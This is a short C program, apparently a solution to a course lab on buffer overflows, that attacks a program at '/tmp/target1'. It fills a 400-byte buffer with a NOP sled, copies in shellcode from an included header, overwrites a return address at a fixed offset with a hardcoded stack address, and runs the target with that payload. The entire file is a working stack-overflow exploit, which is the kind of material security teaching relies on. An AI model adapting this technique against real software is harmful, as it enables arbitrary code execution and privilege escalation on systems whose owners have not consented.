#include <string.h>
#include <unistd.h>
#include "shellcode.h"
#include "write_xploit.h"

#define TARGET "/tmp/target1"
#define DEFAULT_OUTPUT "/tmp/xploit1_output"

int main(int argc, char *argv[])
{
  // TODO determin size of exploit
  char exploit[400];

  // TODO fill exploit buffer
  memset(exploit, 0x90, sizeof(exploit)); // NOP sled
  memcpy(exploit + 100, shellcode, sizeof(shellcode)-1);
  u_int64_t ret = 0x7fffffffdc20; // buf address
  memcpy(exploit + 264, &ret, 8);

  // Write the exploit buffer to a file
  write_xploit(exploit, sizeof(exploit), DEFAULT_OUTPUT);

  char *args[] = { TARGET, DEFAULT_OUTPUT, NULL };
  char *env[] = { NULL };
  execve(TARGET, args, env);
  perror("execve failed.");
  fprintf(stderr, "try running \"sudo make install\" in the targets directory\n");

  return 0;
}